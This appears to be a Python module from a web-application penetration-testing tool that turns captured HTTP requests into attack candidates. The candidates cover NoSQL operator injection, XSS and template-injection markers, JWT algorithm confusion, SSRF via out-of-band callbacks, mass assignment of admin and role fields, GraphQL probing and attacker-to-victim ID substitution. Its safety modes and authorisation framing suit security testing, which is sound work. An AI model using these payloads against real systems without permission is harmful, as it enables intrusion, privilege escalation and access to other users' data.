from __future__ import annotations

import json
import os
import copy
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from alisx.core.loader import load_dir
from alisx.core.models import RequestEnvelope
from alisx.nexus.entity_warehouse import EntityWarehouse
from alisx.nexus.boundary_action_model import is_hard_boundary_action


SAFE_TEXT_FIELDS = ("slug", "nickname", "display", "name", "bio", "search", "query", "filter", "language", "theme", "timezone", "comment", "title")
IDENTITY_FIELDS = ("id", "user", "account", "wallet", "kyc", "session", "affiliate", "owner", "referral")
CLIENT_TRUST_FIELDS = ("role", "isAdmin", "admin", "verified", "isVerified", "status", "ownerId", "userId", "accountId", "commissionPlanId", "feeGroupId", "kycStatus", "limit", "tier")


@dataclass
class PayloadCandidate:
    module: str
    target_url: str
    method: str
    role: str
    mode: str
    payload: Any
    reason: str
    risk: str = "safe"
    headers: dict[str, str] | None = None
    expected: str = "deny_or_sanitize"
    operator: str = "kraeved"
    meta: dict[str, Any] = field(default_factory=dict)


def enabled(name: str, default: str = "false") -> bool:
    return os.getenv(name, default).strip().lower() in {"1", "true", "yes", "on"}


def _is_dangerous(e: RequestEnvelope | str) -> bool:
    if isinstance(e, str):
        return is_hard_boundary_action(e, "GET", None)
    return is_hard_boundary_action(e.url, e.method, e.body)


def _copy_body(body: Any) -> Any:
    try:
        return copy.deepcopy(body)
    except Exception:
        return json.loads(json.dumps(body, default=str))


class ActivePayloadGenerator:
    """High-signal payload generator with explicit execution modes.

    The generator is intentionally serious: it creates real candidates for NoSQL,
    JWT review, XSS contexts, SSRF/OOB, GraphQL, HPP, type confusion and client
    trust. The execution decision is separated from generation:

    - auto_safe: read-only or same-value parser checks;
    - guarded: low-impact probes that TaskRunner can execute when enabled;
    - guided / guided_oob: high-risk vectors are written to reports for authorised
      manual validation or future internal sandbox use.
    """

    def __init__(self, input_dir: str | Path = "data/input", reports_dir: str | Path = "data/reports"):
        self.input_dir = Path(input_dir)
        self.reports_dir = Path(reports_dir)
        self.warehouse = EntityWarehouse()
        self.operator = os.getenv("ALISX_OPERATOR_ID", "kraeved")

    def generate(self, limit: int | None = None) -> list[PayloadCandidate]:
        reqs = [e for e in load_dir(self.input_dir) if not _is_dangerous(e)]
        reqs = sorted(reqs, key=self._score_request, reverse=True)
        out: list[PayloadCandidate] = []
        for e in reqs:
            out.extend(self.hpp(e))
            out.extend(self.type_confusion(e))
            out.extend(self.mass_assignment(e))
            out.extend(self.graphql_introspection(e))
            out.extend(self.graphql_field_probe(e))
            out.extend(self.nosql(e))
            out.extend(self.jwt_confusion(e))
            out.extend(self.xss_contexts(e))
            out.extend(self.ssrf_oob(e))
            out.extend(self.entity_substitution(e))
            out.extend(self.format_shift(e))
            if limit and len(out) >= limit:
                return out[:limit]
        return out[: limit or int(os.getenv("ALISX_PAYLOAD_GENERATOR_LIMIT", "600"))]

    def _score_request(self, e: RequestEnvelope) -> int:
        blob = (e.url + " " + json.dumps(e.body, default=str)[:2500] + " " + json.dumps(e.response_body, default=str)[:2500]).lower()
        score = 0
        for term in ("graphql", "account", "wallet", "kyc", "session", "affiliate", "profile", "security", "settings", "api", "pnl", "mfa"):
            if term in blob: score += 10
        if e.status and 200 <= int(e.status) < 300: score += 8
        if isinstance(e.body, dict): score += 15
        if e.method.upper() == "GET": score += 8
        return score

    def _headers(self, extra: dict[str, str] | None = None) -> dict[str, str]:
        h = {"X-ALIS-Operator": self.operator, "X-Requested-By": self.operator}
        if extra: h.update(extra)
        return h

    def hpp(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_HPP", "true") or e.method.upper() != "GET":
            return []
        p = urlparse(e.url)
        q = parse_qsl(p.query, keep_blank_values=True)
        if not q:
            url = e.url + ("&" if "?" in e.url else "?") + "kraeved_probe=1"
            return [PayloadCandidate("HPP Param Pollution", url, "GET", e.role.value, "auto_safe", None, "marker-only query parser probe", "safe", self._headers())]
        variants: list[PayloadCandidate] = []
        for k, v in q[:4]:
            nq = q + [(k, v)]
            url = urlunparse(p._replace(query=urlencode(nq, doseq=True)))
            variants.append(PayloadCandidate("HPP Param Pollution", url, "GET", e.role.value, "auto_safe", None, f"duplicate same-value query parameter `{k}`", "safe", self._headers()))
        return variants

    def type_confusion(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_TYPE_CONFUSION", "true") or not isinstance(e.body, dict):
            return []
        candidates: list[PayloadCandidate] = []
        body = _copy_body(e.body); changed = False
        for k, v in list(body.items())[:12]:
            if isinstance(v, bool): body[k] = str(v).lower(); changed = True
            elif isinstance(v, int): body[k] = str(v); changed = True
            elif isinstance(v, str) and v.isdigit(): body[k] = int(v); changed = True
            elif isinstance(v, str) and any(x in k.lower() for x in IDENTITY_FIELDS): body[k] = [v]; changed = True
        if changed:
            candidates.append(PayloadCandidate("Type Confusion JSON", e.url, e.method, e.role.value, "guarded", body, "scalar/array/string-number type swap", "guarded", self._headers({"Content-Type":"application/json"})))
        return candidates

    def mass_assignment(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_MASS_ASSIGNMENT", "true") or not isinstance(e.body, dict):
            return []
        body = _copy_body(e.body)
        for key in CLIENT_TRUST_FIELDS:
            if key not in body:
                if key.lower().endswith("id"):
                    body[key] = "00000000-0000-0000-0000-000000000000"
                elif "admin" in key.lower() or "verified" in key.lower():
                    body[key] = False
                else:
                    body[key] = "KRAEVED_SHOULD_BE_REJECTED"
        return [PayloadCandidate("Mass Assignment Hidden", e.url, e.method, e.role.value, "guarded", body, "hidden client-trust fields must be ignored/rejected", "guarded", self._headers({"Content-Type":"application/json"}))]

    def graphql_introspection(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_GRAPHQL", "true") or "graphql" not in e.url.lower():
            return []
        body = {"query":"query IntrospectionQuery { __schema { queryType { name } mutationType { name } types { name kind fields { name args { name type { name kind ofType { name kind } } } } } } }"}
        return [PayloadCandidate("GraphQL Introspection Burst", e.url, "POST", e.role.value, "auto_safe", body, "schema exposure check", "safe", self._headers({"Content-Type":"application/json"}))]

    def graphql_field_probe(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_GRAPHQL_FIELD_PROBE", "true") or "graphql" not in e.url.lower():
            return []
        fields = ["user { id email user_id mfa_status }", "me { id email }", "viewer { id email }", "account { id balance status }", "sessions { id createdAt ip }"]
        return [PayloadCandidate("GraphQL Read Field Probe", e.url, "POST", e.role.value, "guarded", {"query": "query KraevedProbe { " + f + " }"}, "read-only common private field boundary probe", "guarded", self._headers({"Content-Type":"application/json"})) for f in fields]

    def nosql(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_NOSQL", "true") or not isinstance(e.body, dict):
            return []
        payloads: list[PayloadCandidate] = []
        for op in ({"$ne": None}, {"$exists": True}, {"$regex": ".*"}):
            body = _copy_body(e.body); changed = False
            for k in list(body.keys())[:10]:
                if any(x in k.lower() for x in ("email", "user", "login", "id", "slug", "name", "filter", "query")):
                    body[k] = op; changed = True
                    break
            if changed:
                payloads.append(PayloadCandidate("NoSQL Injection JSON", e.url, e.method, e.role.value, "guided", body, f"NoSQL operator candidate {op}; manual/sandbox validation required", "high", self._headers({"Content-Type":"application/json"})))
        return payloads

    def jwt_confusion(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_JWT", "true"):
            return []
        auth = " ".join(str(v) for k, v in e.headers.items() if k.lower() == "authorization")
        if "bearer" not in auth.lower() or auth.count(".") < 2:
            return []
        return [PayloadCandidate("JWT Key Confusion", e.url, e.method, e.role.value, "guided", {"checks":["alg:none rejected", "HS256/RS256 confusion rejected", "kid/jku ignored unless trusted", "expired token rejected"], "token_source":"captured_authorization_header"}, "JWT algorithm/key/header confusion review candidate", "high", self._headers())]

    def xss_contexts(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_XSS", "true") or not isinstance(e.body, dict):
            return []
        markers = ["kraeved-xss-context-<svg/onload=confirm(1)>", "kraeved-xss-context-\"><img src=x onerror=confirm(1)>", "kraeved-xss-context-${{7*7}}"]
        out: list[PayloadCandidate] = []
        for marker in markers:
            body = _copy_body(e.body); changed = False
            for k, v in list(body.items())[:12]:
                if isinstance(v, str) and any(x in k.lower() for x in SAFE_TEXT_FIELDS):
                    body[k] = marker; changed = True
            if changed:
                out.append(PayloadCandidate("Second-Order XSS", e.url, e.method, e.role.value, "guided", body, "stored/reflected context marker; verify only in authorised UI", "high", self._headers({"Content-Type":"application/json"})))
        return out

    def ssrf_oob(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_SSRF", "false") or not isinstance(e.body, dict):
            return []
        oob = os.getenv("ALISX_OOB_CALLBACK_URL", "").strip()
        if not oob:
            return []
        body = _copy_body(e.body); changed = False
        correlation = f"kraeved-{abs(hash(e.url)) % 1000000}"
        for k in list(body.keys())[:12]:
            if any(x in k.lower() for x in ("url", "uri", "callback", "webhook", "avatar", "image", "redirect", "next")):
                body[k] = oob.rstrip("/") + "/" + correlation
                changed = True
        return [PayloadCandidate("SSRF DNS/OOB", e.url, e.method, e.role.value, "guided_oob", body, f"OOB callback candidate correlation={correlation}", "high", self._headers({"Content-Type":"application/json"}), expected="OOB correlation or safe rejection")] if changed else []

    def entity_substitution(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_ENTITY_SUBSTITUTION", "true"):
            return []
        pairs = self.warehouse.substitution_pairs(limit=30)
        out: list[PayloadCandidate] = []
        raw = e.url + " " + json.dumps(e.body, default=str)
        for p in pairs[:8]:
            a = p["attacker"]["value"]; v = p["victim"]["value"]
            if e.role.value == "attacker" and a in raw:
                out.append(self._sub_payload(e, a, v, "attacker→victim entity substitution"))
            elif e.role.value == "victim" and v in raw:
                out.append(self._sub_payload(e, v, a, "victim→attacker entity substitution"))
        return [x for x in out if x is not None][:8]

    def _sub_payload(self, e: RequestEnvelope, old: str, new: str, reason: str) -> PayloadCandidate | None:
        url = e.url.replace(old, new)
        body = _copy_body(e.body)
        if isinstance(body, str): body = body.replace(old, new)
        elif isinstance(body, dict): body = json.loads(json.dumps(body, default=str).replace(old, new))
        changed = url != e.url or body != e.body
        if not changed: return None
        return PayloadCandidate("Entity Substitution", url, e.method, e.role.value, "auto_safe" if e.method.upper() == "GET" else "guarded", body, reason, "safe" if e.method.upper() == "GET" else "guarded", self._headers({"Content-Type":"application/json"}))

    def format_shift(self, e: RequestEnvelope) -> list[PayloadCandidate]:
        if not enabled("ALISX_CYCLE_PAYLOADS_FORMAT_SHIFT", "true") or not isinstance(e.body, dict) or e.method.upper() not in {"POST", "PUT", "PATCH"}:
            return []
        form = urlencode({k: json.dumps(v, default=str) if isinstance(v, (dict, list)) else str(v) for k, v in e.body.items()})
        return [PayloadCandidate("Format Shift", e.url, e.method, e.role.value, "guided", form, "JSON→form-urlencoded parser mismatch candidate", "guarded", self._headers({"Content-Type":"application/x-www-form-urlencoded"}))]


def build_payload_catalog(input_dir: str | Path = "data/input", reports_dir: str | Path = "data/reports") -> list[PayloadCandidate]:
    gen = ActivePayloadGenerator(input_dir, reports_dir)
    payloads = gen.generate()
    reports = Path(reports_dir); reports.mkdir(parents=True, exist_ok=True)
    data = [asdict(p) for p in payloads]
    (reports / "PAYLOAD_GENERATORS.json").write_text(json.dumps(data, indent=2, ensure_ascii=False, default=str), encoding="utf-8")
    counts: dict[str, int] = {}
    for p in payloads:
        counts[p.mode] = counts.get(p.mode, 0) + 1
    lines = ["# Active Payload Generators 8.5", "", f"Generated candidates: **{len(payloads)}**", "", "## By mode"]
    for k, v in sorted(counts.items()):
        lines.append(f"- {k}: {v}")
    lines += ["", "## Top candidates"]
    for p in payloads[:300]:
        lines.append(f"- **{p.module}** mode=`{p.mode}` risk=`{p.risk}` `{p.method} {p.target_url}` — {p.reason}")
    (reports / "PAYLOAD_GENERATORS.md").write_text("\n".join(lines), encoding="utf-8")
    return payloads


if __name__ == "__main__":
    print(json.dumps([asdict(p) for p in build_payload_catalog()], indent=2, ensure_ascii=False))
